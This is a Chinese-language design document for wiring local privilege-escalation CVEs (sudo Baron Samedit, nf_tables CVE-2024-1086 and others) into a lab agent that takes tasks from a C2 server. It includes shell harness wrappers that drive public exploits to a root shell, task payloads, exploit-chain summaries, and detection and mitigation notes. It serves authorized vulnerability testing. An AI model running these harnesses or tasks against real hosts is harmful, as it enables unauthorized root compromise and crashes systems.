- 人工可读证明行（同时打印，便于报告）：`ATOMIC_LAB_PWNED CVE-2024-1086 uid=0(root)`。

**D. 退出码约定（wrapper 自己编码，Agent 原样透传 `exit_code`）**

| 退出码 | 含义 | Agent 侧表现 | 运维含义 |
|---:|---|---|---|
| 0 | 提权成功，且已完成自证（marker 属主 UID 0 + 内容含 `uid=0(root)` / nonce） | status `ok`，code `""` | 记一次成功；若 `reboot_required` → 回滚快照 |
| 2 | 前置不满足（不是漏洞/未安装/策略不允许），**未做任何破坏性尝试** | status `error`，`ERR_HARNESS_FAILED` | 门控误报，记录到 `test` 备注；不改结论 |
| 3 | 尝试了但未获得 root（布局/偏移/竞态失败），主机应仍可用 | 同上 | 重试或换目标构建；检查 `dmesg` |
| 4 | 可能已破坏内核状态，需重启 | 同上 | 立刻回滚快照，不再重试 |
| 124 | wrapper 内部超时 | 若 wrapper 自己退出 124 → `ERR_HARNESS_FAILED`；若被框架 60s 杀掉 → `ERR_TIMEOUT` | 调大 per-CVE 超时 |
| 其他/信号 | 崩溃（段错误等） | `exit_code` 为 -1 或 128+sig | 查日志；必要时回滚 |

**E. 超时（必须改）**

`privesc_run.go:89` 的 60s 硬编码对内核利用太短。建议：

```go
timeout := 60 * time.Second
if entry, ok := privescEntry(cve); ok && entry.HarnessTimeoutSec > 0 {
    timeout = time.Duration(entry.HarnessTimeoutSec) * time.Second
}
runCtx, cancel := context.WithTimeout(ctx, timeout)
```

`Entry` 增 `HarnessTimeoutSec int json:"harness_timeout_sec,omitempty"`。建议值：3156 = 90，1086 = 120，32463 = 60，23111 = 300（公开 EXP 2–3 分钟，留一倍余量），31431 = 60，DirtyFrag = 120。

**F. 结果丢失问题（1086 / 23111 必读）**

Agent 只有在 `cmd.Run()` 返回后才发 TaskResult。若 harness 让内核 panic，Agent 进程随 VM 一起消失，**任务结果永远到不了 C2**；服务端只会看到 Agent 掉线、任务超时。对策（按可行性排序）：

1. wrapper 在触发前先把 `{cve, task, nonce, started_at}` 写到持久磁盘（如 `/var/tmp/atomic-lab-run/`），成功后写 `ATOMIC_LAB_RESULT` 行到同一文件；重启后运维/后续任务可取证。
2. Agent 侧在 `cmd.Run()` 之前写本地 journal（`taskJournal` 已有？`agent.go` 有 `journal *taskJournal` 字段，但 privesc 路径未使用）——建议把 `local_privesc_run` 的开始/结束也记入 journal，便于崩溃后恢复核对。
3. 靶场侧：VM 配 **串口/串口日志**（`-serial file:...` 或 virtio-console），root shell 的 `id` 输出在 panic 前落盘，作为人工证据截图。
4. 不推荐：把 1086 内置进 Agent（二进制大、版本耦合、必 panic）——保持外部 harness。

**G. 幂等与重试**：框架只调用一次；wrapper 内部可自行重试（1086 的 1 次尝试、23111 的 fork 重试），但**不要**由框架自动重跑（每次运行前须确认快照）。

### 2.4 候选生成与 Agent 任务 payload

**现状**：`tasks.go:208–239` 硬编码候选，新 CVE 不会出现。两个选择：

- 方案 A（小改，推荐先做）：在 `privescCheck` 里为每个新 CVE 加显式块，例如：

```go
// CVE-2021-3156 已有 sudoedit 候选，仅需 catalog 条目即可获得结构化 verdict
// 新增：2026 内核项
if kernelAtLeast(major, minor, patch, 5, 15, 0) && kernelLess(major, minor, patch, 7, 0, 0) {
    res.Candidates = append(res.Candidates,
        privescCandidate{ID: "nft_catchall_2026_23111", CVE: "CVE-2026-23111", Name: "nf_tables catchall chain UAF", Confidence: "low", Reason: "kernel range hint; requires userns + nf_tables, per-build offsets; see catalog gate"},
        privescCandidate{ID: "copyfail_2026_31431", CVE: "CVE-2026-31431", Name: "CopyFail algif_aead page-cache write", Confidence: "low", Reason: "kernel >= 4.17; AF_ALG AEAD required; verify vendor fix"},
        privescCandidate{ID: "dirtyfrag_esp_2026_43284", CVE: "CVE-2026-43284", Name: "Dirty Frag (ESP-in-UDP page-cache write)", Confidence: "low", Reason: "kernel >= 4.11; userns + xfrm/esp required; verify vendor fix"},
        privescCandidate{ID: "dirtyfrag_rxrpc_2026_43500", CVE: "CVE-2026-43500", Name: "Dirty Frag (rxrpc page-cache write)", Confidence: "low", Reason: "kernel >= 5.3; rxrpc + rxkad required; verify vendor fix"},
    )
}
```

- 方案 B（中期）：新增 `linuxvuln.CandidateHints(host)`，从 `Catalog()` 遍历 `LocalPrivesc` 条目，凡 `Evaluate != ineligible` 且带 `CandidateHint` 标记的条目生成候选。避免 tasks.go 继续膨胀。**建议本次只做 A，B 列为技术债。**

**payload（运维/API 侧）**：

```json
POST /api/v1/tasks
{
  "type": "local_privesc_run",
  "target_selector": "agent-<agent-id>",
  "priority": 50,
  "ttl_seconds": 0,
  "idempotency_key": "lpe-3156-<vm>-run1",
  "payload": { "cve": "CVE-2021-3156" }
}
```

也接受 `{"id":"CVE-2026-23111"}`（大小写不敏感）。`target_selector` 也可为 `"all"`（不建议对破坏性项使用）。检查类任务 payload 为空：`{"type":"local_privesc_check","target_selector":"agent-<id>"}`。

### 2.5 现有返回结构与错误码（写报告时引用）

| 场景 | status | code | result |
|---|---|---|---|
| 未开启开关 | error | `ERR_PRIVESC_RUN_DISABLED` | `{error, code}` |
| CVE 不在 LocalPrivesc catalog | error | `ERR_INVALID_PAYLOAD` | 同上 |
| 无 harness 目录 / 无可执行文件（含符号链接、缺 x 位） | error | `ERR_LAB_HARNESS_REQUIRED` | 同上 |
| harness 超时（框架 60s） | error | `ERR_TIMEOUT` | `{error, code}`（**无 output**） |
| 任务被取消 | error | `ERR_CANCELLED` | 同上 |
| harness 非零退出 | error | `ERR_HARNESS_FAILED` | `{cve, harness, exit_code, output, error, eligibility, eligibility_note}` |
| harness 退出 0 | ok | `""` | `{cve, harness, exit_code:0, output, note, eligibility, eligibility_note}` |

`eligibility_note` 固定为 `"advisory only: operator-supplied lab harness was executed regardless of the eligibility verdict"`——报告里必须如实写明"门控不阻断执行"。

---

## 3. 逐 CVE 深度设计

> 每条固定 9 个小节：组件与根因 / 受影响版本 / 利用前提 / 公开 PoC 与成熟度 / 利用链与副作用 / Atomic-Lab 接入 / 隔离靶场镜像 / 验证步骤与成功信号 / 检测与缓解。

---

### 3.1 CVE-2021-3156 — sudo Baron Samedit（sudoedit 参数反转义堆溢出）

#### 3.1.1 组件与根因

- 组件：sudo 前端（`sudoedit` 参数解析、shell 模式参数转义/反转义）与 sudoers 策略插件。
- 根因（sudo.ws 公告原文口径）：shell 模式（`-s`/`-i`）下 sudo 会用反斜杠转义命令参数，sudoers 插件随后在评估策略前用 `sudo_unescape_cmnd()` 去掉转义。反转义代码在参数以**未转义的反斜杠结尾**时会读到字符串末尾之后；正常情况下 sudo 已把所有反斜杠转义过所以无害。但命令解析的另一处缺陷允许 `sudoedit` 带上 `-s`/`-i`，此时并不真正执行命令、也就没有转义参数，而反转义逻辑只检查了"shell 标志"而未检查"是否真的在跑命令"——这个不一致导致堆缓冲区溢出。
- 关键点：**溢出发生在认证/策略评估之前**，用户不必在 sudoers 中、不需要口令。

#### 3.1.2 受影响版本（精确）

| 范围 | 版本 | 证据 |
|---|---|---|
| 上游受影响 | `1.7.7`–`1.7.10p9`、`1.8.2`–`1.8.31p2`、`1.9.0`–`1.9.5p1` | sudo.ws 安全公告 `unescape_overflow`（一级） |
| 上游修复 | `1.8.32`、`1.9.5p2`（任一已装即修；前端与 sudoers 插件打其一即可阻断，官方建议全打） | 同上 |
| 不在范围 | `1.7.11` 之后至 `1.8.1`（1.8.0/1.8.1 不在公告列表）、`1.8.32+`、`1.9.5p2+` | 同上 |
| 发行版修复（参考值，**落地前必须以发行版公告 / `apt-cache policy sudo` 复核**） | Ubuntu 20.04 `1.8.31-1ubuntu1.2`；Ubuntu 18.04 `1.8.21p2-3ubuntu1.4`；Debian 10 `1.8.27-1+deb10u3`；RHEL 7 `1.8.23-10.el7_9.1`；RHEL 8 `1.8.29-6.el8_3.1` | 公开公告的常见值，本文未逐条抓取 USN/RHSA |
| 已修复的发行版基线 | Debian 11 发布即 `1.9.5p2-1`；Ubuntu 22.04 为 `1.9.5p2` 系列 | 底稿 §8 |

#### 3.1.3 利用前提

- 本地非特权用户；`sudo`/`sudoedit` 已安装且 **setuid root**（发行版默认）；`/etc/sudoers` 存在。
- **不需要** sudoers 里列出该用户，**不需要**口令，**不需要**任何内核配置、userns、网络或 glibc 特性。
- 不受影响：Alpine/容器镜像未装 sudo；sudo 被剥离 setuid；只装了 doas 等替代品。
- 架构：公开 EXP 主要是 amd64（堆布局/偏移绑定具体 sudo 构建）；arm64 仅元数据。仓库条目 `Arch: ["amd64"]`。

#### 3.1.4 公开 PoC / EXP 与成熟度

| 来源 | 类型 | 目标 | 说明 |
|---|---|---|---|
| [sudo.ws advisory: Buffer overflow in command line unescaping](https://www.sudo.ws/security/advisories/unescape_overflow/) | 一级公告 | 通用 | 版本范围 + 官方只读自检 `sudoedit -s /` |
| [Qualys advisory / blog（2021-01-26）](https://blog.qualys.com/vulnerabilities-research/2021/01/26/cve-2021-3156-heap-based-buffer-overflow-in-sudo-baron-samedit) | 研究分析 | Ubuntu 20.04/18.04、Debian 10 等 | 根因与堆布局；Qualys 未立即放 exploit |
| `blasty/CVE-2021-3156`（GitHub，`sudo-hax-me-a-sandwich`） | 公开 EXP（C） | 特定 Ubuntu 18.04/20.04、Debian 10 构建 | **不需要口令**，按目标选择内置偏移表；最常被引用 |
| GitHub 上大量 `CVE-2021-3156` PoC / 复现仓库 | PoC | 多为 Ubuntu 20.04 | 质量参差，部分只触发崩溃 |
| Metasploit `exploit/linux/local/sudo_baron_samedit` | 框架模块 | 多发行版 | 成熟度佐证（只说明公开可利用度） |

- 成熟度：**极高**。有在野利用报道（底稿 §4.1）；CERT-EU 2021-007 预警。
- 类型：**本地提权（LPE）**，不涉及容器逃逸语义。

#### 3.1.5 典型利用链与副作用

- 链：构造以未转义反斜杠结尾的参数 → 触发 `sudoedit`（shell 模式标志被置位）→ 反转义越界读/写 → 堆缓冲区溢出 → 破坏 sudo 进程内堆对象（如服务/插件结构或函数指针）→ 以 euid 0 执行受控命令。公开 EXP 大多直接拉起 root shell。
- **panic**：不会。纯用户态堆破坏，只可能让 sudoedit 进程段错误/abort。
- **需重试**：取决于是否选对目标构建；选对时确定性成功。选错 → sudoedit 崩溃，系统其余部分不受影响。
- **文件系统**：不改持久文件（可能留下 core dump，视 ulimit；EXP 自身可能创建临时目录/脚本）。无需重启。
- 副作用可写进 catalog：只崩 sudoedit、不崩内核；公开 EXP 绑定具体构建。

#### 3.1.6 Atomic-Lab 接入

**(a) catalog 条目（新增；放在 `Catalog()` 的 userland-lpe 段）**

```go
{
    ID: "CVE-2021-3156", CVE: "CVE-2021-3156",
    Name: "sudo sudoedit shell-mode argument unescaping heap overflow (Baron Samedit)", Year: 2021,
    Component: "sudo (sudoedit argument parsing / sudoers plugin)", Category: "userland-lpe",
    Affected:      "sudo 1.7.7-1.7.10p9, 1.8.2-1.8.31p2, 1.9.0-1.9.5p1; upstream fixed in 1.8.32 / 1.9.5p2",
    Preconditions: "Local unprivileged user; setuid-root sudo + /etc/sudoers present; no password and no sudoers entry required for the vulnerable flow",
    Confidence:    "high", LocalPrivesc: true, LabOnly: true,
    Sources: []string{
        "https://www.sudo.ws/security/advisories/unescape_overflow/",
        "https://blog.qualys.com/vulnerabilities-research/2021/01/26/cve-2021-3156-heap-based-buffer-overflow-in-sudo-baron-samedit",
        "https://nvd.nist.gov/vuln/detail/CVE-2021-3156",
    },
    Arch: []string{"amd64"}, // 公开 EXP 绑定具体构建；其余架构仅元数据
    Package: "sudo",
    PackageMin: "1.7.7",
    // 新增字段（§2.1）：1.8.32 只修 1.8 系列，1.9.5p2 修 1.9 系列；
    // 不能用单调的 PackageFixed（1.9.5p1 >= 1.8.32 会被误判为已修）。
    PackageFixedSeries: []string{"1.8.32", "1.9.5p2"},
    RequiredFeatures:   []string{"sudo_setuid"}, // 新增特征（§2.2）
    TestedDistros:      []string{"ubuntu 18.04", "ubuntu 20.04", "debian 10"},
    DistroFixes: map[string][]string{
        "ubuntu 18.04": {"1.8.21p2-3ubuntu1.4"},
        "ubuntu 20.04": {"1.8.31-1ubuntu1.2"},
        "debian 10":    {"1.8.27-1+deb10u3"},
        // 落地前以 USN/RHSA 复核；其余发行版走 unknown
    },
    SideEffects: []string{
        "userland heap corruption inside the setuid sudo process only; a build mismatch crashes sudoedit, not the kernel",
        "public exploits are bound to specific sudo builds (Ubuntu 18.04/20.04, Debian 10); other builds need re-targeting of the public PoC",
        "no persistent file modification; no reboot required",
    },
    Reliability: "high",
    HarnessTimeoutSec: 90, // 新增字段（§2.3 E）
},
```

`supportFor(id)` 增加：

```go
case "CVE-2021-3156":
    return "no builtin; external wrapper PrivescHarnessDir/CVE-2021-3156 drives an operator-supplied public PoC and verifies a root-owned marker; EnablePrivescRun=true required"
```

**(b) 门控需要检测的主机事实**

| 事实 | 现有 | 需新增 |
|---|---|---|
| `Packages["sudo"]` | ✅ dpkg/rpm 已采 | — |
| sudo 是否 setuid | ❌ | `Features["sudo_setuid"] = isSetuidRegular("/usr/bin/sudo") \|\| isSetuidRegular("/bin/sudo")` |
| 发行版/版本、内核 | ✅ | — |
| 是否已修（发行版回移） | 机制已有 | 填 `DistroFixes`；未列出的发行版 → unknown（已列为 tested 之外的 unknown） |

**(c) 候选与任务**

- `local_privesc_check`：现有 `sudoedit` 候选（`tasks.go:235`）自动获得结构化 verdict，**无需改候选代码**。
- `local_privesc_run`：`{"cve":"CVE-2021-3156"}` → 无内置 → 找 `PrivescHarnessDir/CVE-2021-3156`。

**(d) harness 形态（外部 wrapper，必须自己驱动 root shell 并自证）**

```sh
#!/bin/sh
# CVE-2021-3156 Atomic-Lab harness wrapper（运维提供；本文件只做编排与取证，不含利用逻辑）
set -u
DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
CVE="CVE-2021-3156"
NONCE="${ATOMIC_LAB_RUN_NONCE:-manual}"
PROOF="${ATOMIC_LAB_PROOF_DIR:-/tmp}/pwned-$NONCE"
rm -f "$PROOF" 2>/dev/null || true

BIN="$DIR/CVE-2021-3156.d/<PUBLIC_POC_BINARY>"   # 例如 blasty 的 sudo-hax-me-a-sandwich
TARGET="<PUBLIC_POC_TARGET_ID>"                   # 按靶场 sudo 构建选择 PoC 内置 target
[ -x "$BIN" ] || { echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"missing_public_poc\"}"; exit 2; }

# 公开 PoC 会拉起 root shell 并从 stdin 读命令：把取证命令喂进去，然后 exit
printf 'id -u > %s; id >> %s; exit\n' "$PROOF" "$PROOF" | "$BIN" "$TARGET" >/dev/null 2>&1 || true

if [ "$(stat -c %u "$PROOF" 2>/dev/null || echo -1)" = "0" ] && grep -q 'uid=0(root)' "$PROOF" 2>/dev/null; then
  echo "ATOMIC_LAB_PWNED $CVE uid=0(root)"
  echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":true,\"uid\":0,\"marker\":\"$PROOF\",\"reboot_required\":false,\"attempts\":1}"
  exit 0
fi
echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"no_root_owned_marker\"}"
exit 3
```

要点：① 真实 PoC 二进制放 `CVE-2021-3156.d/`，wrapper 用 `$(dirname "$0")` 定位，不依赖 cwd；② 若选用的公开 PoC 不自带 shell 交互（只打补丁或直接执行命令），按其非交互用法调整调用，不要改 PoC 源码；③ 证明命令写进 root shell 的 stdin，marker 放在 Agent 拥有的 0700 目录（`ATOMIC_LAB_PROOF_DIR`），校验属主 UID=0 且内容含 `uid=0(root)`；④ 退出码按 §2.3 D：0/2/3。

**(e) Agent 侧返回（预期）**

```json
{"cve":"CVE-2021-3156","harness":"CVE-2021-3156","exit_code":0,
 "output":"ATOMIC_LAB_PWNED CVE-2021-3156 uid=0(root)\nATOMIC_LAB_RESULT {...}\n",
 "note":"operator-supplied lab harness executed",
 "eligibility":{"verdict":"eligible","reasons":["host GOOS is linux","arch amd64 is in the supported set [amd64]","package sudo 1.8.31-1ubuntu1 is inside the affected window (min=\"1.7.7\" max=\"\") and below every known upstream fix","package sudo 1.8.31-1ubuntu1 is below the ubuntu 20.04 vendor-fixed version(s) [1.8.31-1ubuntu1.2]","required feature sudo_setuid is present","distro ubuntu 20.04 matches tested distro line \"ubuntu 20.04\"","exploit reliability is rated high","side effect: ..."]},
 "eligibility_note":"advisory only: operator-supplied lab harness was executed regardless of the eligibility verdict"}
```

（示例中 `1.8.31-1ubuntu1` 是窗口内版本 → eligible；若为 `1.8.31-1ubuntu1.2` 则 `DistroFixes` 命中且 ≥，verdict 变 ineligible。完整 fixture 见 §6。）

**(f) 门控样例**

| 主机 fixture | 预期 verdict | 关键原因 |
|---|---|---|
| ubuntu 20.04 / sudo `1.8.31-1ubuntu1` / `sudo_setuid=true` | eligible | 包在窗口、低于 1.8.31-1ubuntu1.2、特征为真 |
| ubuntu 20.04 / sudo `1.8.31-1ubuntu1.2` | ineligible | `DistroFixes` 命中且 ≥ |
| ubuntu 24.04 / sudo `1.9.15p5-3ubuntu5.24.04.1` | ineligible | ≥ `1.9.5p2`（同 1.9 系列） |
| 任意 / sudo `1.8.32-0ubuntu1` | ineligible | 同 1.8 系列 ≥ 1.8.32 |
| 任意 / 未采到 sudo 包版本 | unknown | 包版本未上报 |
| 任意 / `sudo_setuid` 缺失（/usr/bin/sudo 非 setuid 或不存在） | unknown 或 ineligible | 注意 `probeFeatures` 总会写 `sudo_setuid`（false 也算已上报）→ 应为 **ineligible** |
| Alpine（无 dpkg/rpm sudo） | unknown | 包清单缺失 |

#### 3.1.7 隔离靶场镜像

| 镜像 | 关键版本（修复前） | 说明 |
|---|---|---|
| **Ubuntu 20.04.x（快照）** | sudo `1.8.31-1ubuntu1`（或更早）、内核 `5.4.0-x` 或 `5.15.0-x` 均可 | 与 blasty EXP 的 target 表对齐；首选 |
| Ubuntu 18.04.6（旧快照） | sudo `1.8.21p2-3ubuntu1.x`（< 1.4） | 备选 target |
| Debian 10 buster（快照） | sudo `1.8.27-1` 或 `+deb10u1/u2` | 第三个 target |
| 阴性对照 | 同镜像 `apt-get install --only-upgrade sudo` 至 `1.8.31-1ubuntu1.2`（或 Debian 10 的 `+deb10u3`） | 预期 check=ineligible、run 退出 3、`sudoedit -s /` 输出 usage |

快照：VM 开机后 `virsh snapshot-create-as`/VMware 快照；Host-only 网络；可离线。无需特殊内核配置。

#### 3.1.8 验证步骤与预期成功信号

1. **只读版本确认**：`dpkg -l sudo` / `sudo -V | head -1` → 应落在窗口内（如 `Sudo version 1.8.31`）。
2. **官方只读自检**（非利用，sudo.ws 推荐）：`sudoedit -s /`
   - 漏洞版本：提示口令或 `sudoedit: /: not a regular file`；
   - 已修补：打印 `usage: sudoedit ...`；
   - 只打了 sudoers 插件：`sudoedit: invalid mode flags from sudo front end: 0x20002`（同样不可利用）。
3. 部署 wrapper + PoC 二进制到 `PrivescHarnessDir`（确认 `chmod 755`、**不是符号链接**）。
4. 以普通用户（非 root）启动 Agent：`ATOMIC_ENABLE_PRIVESC_RUN=1 ATOMIC_PRIVESC_HARNESS_DIR=/opt/atomic-lab/harnesses ./agent ...`。
5. 发 `local_privesc_check` → 候选 `sudoedit` / CVE-2021-3156 带 `eligibility.verdict=eligible`。
6. 发 `local_privesc_run {"cve":"CVE-2021-3156"}` → 预期 status `ok`、`exit_code:0`、output 含 `ATOMIC_LAB_PWNED CVE-2021-3156 uid=0(root)` 与 `ATOMIC_LAB_RESULT {... "root":true ...}`；人工在 VM 内确认 marker 文件属主为 root。
7. 阴性对照：升级 sudo 后重复 5/6 → check 变 `ineligible`，run 返回 `ERR_HARNESS_FAILED`、`exit_code:3`、无 marker。
8. 快照回滚。

**成功信号（三层，缺一不可）**：harness 退出码 0；root 属主 marker 内容含 `uid=0(root)`；Agent 返回的 `eligibility` 为 eligible 或 unknown（若是 ineligible 而 run 成功，说明门控需修正，如缺发行版回移值）。

#### 3.1.9 检测与缓解

- 检测：资产清点 `sudo -V`/包版本对照公告；auditd 规则监控非特权用户执行 `sudoedit` 且 argv 含 `-s`/`-i`（`execve` 审计）；sudo 进程对非法参数的 SIGSEGV/SIGABRT；EDR 对 `sudoedit -s` + 尾随反斜杠 + 超长参数的组合告警。
- 缓解：升级到 `1.8.32`/`1.9.5p2` 或发行版回移包；无官方 workaround（公告明确 "None"）；临时可将 sudoedit 权限收敛（移除 sudoers 的 sudoedit 授权并不能阻断，因为溢出在策略前）；非必要不给 setuid 的 sudo 不能算完整缓解（sudo 本身是提权工具）。限制本地交互登录只是缩小入口。

---

### 3.2 CVE-2024-1086 — nf_tables use-after-free / double-free（门控已有，补验收）

#### 3.2.1 组件与根因

- 组件：Linux 内核 netfilter nf_tables（`nft_verdict_init()` 对 drop 类 verdict 的正数 error 参数处理不当 → `nf_hook_slow()` 路径中对 skb 的双重释放 → UAF）。
- 公开 EXP 的利用思路（Notselwyn）：double-free 做 page-level 堆喷 → "Dirty Pagedirectory" 拿到页表级任意物理内存读写 → 覆盖 `modprobe_path` → 触发未知二进制格式执行 root 命令。此描述仅用于理解副作用与门控，不构成实现步骤。

#### 3.2.2 受影响版本

| 口径 | 范围 | 证据 |
|---|---|---|
| 漏洞本身（上游） | 约 `3.15` 起至 `6.8-rc1`（除已打补丁的稳定分支） | Notselwyn README（作者口径，一级来源为上游 commit） |
| 公开 EXP 可用窗口 | `5.14` – `6.6`（含），排除已修分支 `5.15.149+`、`6.1.76+`、`6.6.15+` | 同上 |
| 已修上游 | `5.15.149`、`6.1.76`、`6.6.15`（2024-02） | 同上 |
| 发行版（仓库已有） | Ubuntu 22.04 修于 `5.15.0-101`（USN-6686-1）、23.10 修于 `6.5.0-26`；catalog 的 `DistroFixes` 已填 | `catalog.go:101–104` |
| 其它发行版 | Debian 12（6.1 系列 < 6.1.76 受影响）、Ubuntu 23.04（6.2）、Ubuntu 20.04（5.15 HWE / 5.4 不在 EXP 窗口）等，以厂商公告为准 | 底稿 §4.2 |

catalog 现有门控：`Arch amd64`、`KernelMin 5.14`、`KernelMax 6.6`、`KernelFixed [5.15.149, 6.1.76, 6.6.15]`、`RequiredConfig [CONFIG_USER_NS, CONFIG_NF_TABLES]`、`ExcludedConfig [CONFIG_INIT_ON_ALLOC_DEFAULT_ON]`（`ExcludedConfigMinKernel 6.4`）、`RequiredFeatures [unprivileged_userns]`、`TestedDistros [ubuntu 22.04, ubuntu 23.10]`、`DistroFixes`、`RiskOfCrash true`、`NeedsReboot true`、`Reliability high`（`catalog.go:82–111`）。

#### 3.2.3 利用前提

- 本地非特权用户；**unprivileged userns 可用**（`kernel.unprivileged_userns_clone=1` 或 `user.max_user_namespaces>0`，且未被 AppArmor 限制）；`CONFIG_USER_NS=y`、`CONFIG_NF_TABLES=y`（Debian/Ubuntu 默认，模块 autoload）。
- 内核 `5.14–6.6`；**`6.4+` 且 `CONFIG_INIT_ON_ALLOC_DEFAULT_ON=y` 时 EXP 失效**（含 Ubuntu 6.5 常见构建）。
- EXP 仅测 x64/amd64；对网络负载/高密度 WiFi 环境**非常不稳定**（Notselwyn README 明说）；>32GiB 物理内存需改 `CONFIG_PHYS_MEM`。
- 无 `CAP_NET_ADMIN` 的普通 shell 即可（userns 内自取）；容器内如允许 userns 也能触发 → 对节点是逃逸面。

#### 3.2.4 公开 PoC / EXP 与成熟度

| 来源 | 类型 | 说明 |
|---|---|---|
| [Notselwyn/CVE-2024-1086](https://github.com/Notselwyn/CVE-2024-1086)（[README](https://raw.githubusercontent.com/Notselwyn/CVE-2024-1086/main/README.md)、[write-up](https://pwning.tech/nftables/)） | 完整 EXP（C，v1.0.0 release 有 amd64 预编译二进制；也支持 fileless/memfd 运行） | KernelCTF 镜像成功率 99.4%；"universal LPE"；**根后内核会 panic 是作者有意保留的副作用** |
| `internal/linuxvuln/tools.go` 的 `CVE-2024-1086` 条目（40–46 行） | 仓库参考 | `ReleaseURL` 直指 v1.0.0 `exploit` 二进制；文案要求改名放 `PrivescHarnessDir/CVE-2024-1086` |
| CISA KEV | 在野利用 | 底稿 §4.2；多个勒索/挖矿家族使用 |
| GitHub 上大量复现/改写（不同目标内核） | PoC/EXP | 质量参差；本设计只推荐 Notselwyn 官方二进制作为 harness |

- 成熟度：**极高**。
- 类型：**本地提权**（容器内可用 → 对宿主机是容器逃逸面）。

#### 3.2.5 利用链与副作用（决定验收方式）

- 在 userns 内创建 nftables 规则触发 double-free → 页级 UAF 堆喷 → 页表/物理内存读写 → 覆写 `modprobe_path` → 触发 root 执行。
- **panic：是，必然（作者故意）。** README 原文：内核 panic 是运行 EXP 后的副作用，"deliberately hasn't been fixed"；但 root shell 可用、可在 panic 前落盘持久化。因此：
  - 根 shell 拿到后必须**立刻**写 proof 文件（wrapper 已做）；
  - Agent 可能来不及回传 TaskResult 就随 VM 消失 → **预期服务端看到的是任务超时/Agent 离线，而非 `ok`**；验收要同时看 VM 内 marker 与串口日志（§2.3 F）。
- 不稳定因素：活跃网络/WiFi 流量；>32GiB 内存需调整编译常量；`INIT_ON_ALLOC_DEFAULT_ON` 使 EXP 失效。
- 文件系统：EXP 本身不改盘（除 `modprobe_path` 指向的临时文件与 root shell 后续命令）；panic 后需回滚快照。`NeedsReboot=true` 已标注。

#### 3.2.6 Atomic-Lab 接入

**(a) catalog**：**不需要改**。现有 Entry 的 `ExploitSupport` 已写明 `external-harness-required (PrivescHarnessDir/<CVE>)`；`tools.go` 已给下载地址。可选择只把 `HarnessTimeoutSec` 默认按 CVE 设为 120（§2.3 E）。

**(b) 门控复核结论**（建议顺手修的 2 处）：

1. `unprivileged_userns` 未考虑 `kernel.apparmor_restrict_unprivileged_userns=1`（Ubuntu 24.04+）。对 1086 影响有限（Ubuntu 24.04 内核 6.8 已在 `KernelMax 6.6` 之外 → ineligible），但同一特征被 23111/DirtyFrag 共用，建议按 §2.2 统一修正。
2. `ExcludedConfig` 依赖读到 `CONFIG_INIT_ON_ALLOC_DEFAULT_ON`；读不到配置时该键缺失 → unknown（正确）。但注意 `ExcludedConfigMinKernel "6.4"` 用 `compareBound(kernel,"6.4")`：Ubuntu `6.5.0-26-generic` → tokens [6,5,0,...] vs [6,4] → 5>4 → 适用；`6.8.0-101-generic` → 适用；正确。

**(c) harness 形态：wrapper（不是裸二进制）**

Notselwyn 的 `exploit` 默认会拉起 root shell；Agent 调用时 stdin 是 `/dev/null`，shell 会立即 EOF 退出，**拿不到任何证明**。所以必须包一层：

```sh
#!/bin/sh
# CVE-2024-1086 Atomic-Lab harness wrapper：驱动公开 EXP 的 root shell，抢在 panic 前写证
set -u
DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
CVE="CVE-2024-1086"
NONCE="${ATOMIC_LAB_RUN_NONCE:-manual}"
PROOF="${ATOMIC_LAB_PROOF_DIR:-/tmp}/pwned-$NONCE"
RUNLOG="${ATOMIC_LAB_RUNLOG:-/var/tmp/atomic-lab-$CVE.log}"   # 持久盘：panic 后仍可取证
rm -f "$PROOF" 2>/dev/null || true
echo "start cve=$CVE nonce=$NONCE at=$(date -u +%FT%TZ)" >> "$RUNLOG" 2>/dev/null || true

# 关键：用 stdin 把取证命令喂给 EXP 拉起的 root shell，执行完立刻 exit
printf 'id -u > %s; id >> %s; exit\n' "$PROOF" "$PROOF" | "$DIR/CVE-2024-1086.d/exploit"
RC=$?

if [ "$(stat -c %u "$PROOF" 2>/dev/null || echo -1)" = "0" ] && grep -q 'uid=0(root)' "$PROOF" 2>/dev/null; then
  echo "ATOMIC_LAB_PWNED $CVE uid=0(root)"
  echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":true,\"uid\":0,\"marker\":\"$PROOF\",\"side_effects\":[\"kernel_panic_expected\"],\"reboot_required\":true,\"attempts\":1}"
  echo "root at=$(date -u +%FT%TZ) rc=$RC" >> "$RUNLOG" 2>/dev/null || true
  exit 0    # 尽快退出；panic 可能在数秒内到达，Agent 未必来得及回传
fi
echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"rc\":$RC}"
exit 3
```

- 注意：`ATOMIC_LAB_RUNLOG` 需落在持久盘（非 tmpfs），且目录对 Agent 用户可写；panic 后重启 VM 可读。
- 若包装的 EXP 版本支持非交互执行（例如带"执行命令后退出"选项的社区改写），可改用其官方参数，不必用 stdin 喂管道。
- 若运维直接放裸二进制 `exploit` 改名 `CVE-2024-1086`：stdin EOF → root shell 立刻退出 → EXP 可能退出 0 但 **output 无任何证明**、marker 不存在 → Agent 会报 `ok/exit_code 0`，这是**假成功**。必须在验收清单里禁止这种放法，或让 Agent 对 `exit_code==0` 增加"结构化结果或 marker 必须存在"的校验（建议加，见 §5.3）。

**(d) payload**：`{"cve":"CVE-2024-1086"}`；`local_privesc_check` 现有 `nf_tables_2024_1086` 候选自动带 verdict。

**(e) 预期返回**：成功时 `status=ok, exit_code=0, output` 含两行标记；但更常见的是**无返回**（panic 先到）。报告里应把两种都写成预期路径。

#### 3.2.7 隔离靶场镜像

| 镜像 | 内核（修复前） | 备注 |
|---|---|---|
| **Ubuntu 22.04（快照）** | `5.15.0-100-generic` 或更早（< `5.15.0-101`） | catalog `TestedDistros` 与 `DistroFixes 5.15.0-101` 对齐；`INIT_ON_ALLOC` 不适用于 5.15（<6.4） |
| Ubuntu 23.10（快照） | `6.5.0-25-generic` 或更早（< `6.5.0-26`） | 注意 6.5 若构建带 `INIT_ON_ALLOC_DEFAULT_ON` 则 EXP 失效 → 先读 config |
| Debian 12（快照） | `6.1.0-1x-amd64`（< 6.1.76 系列） | 未列入 `TestedDistros` → 门控为 unknown（需人判）；可作对照 |
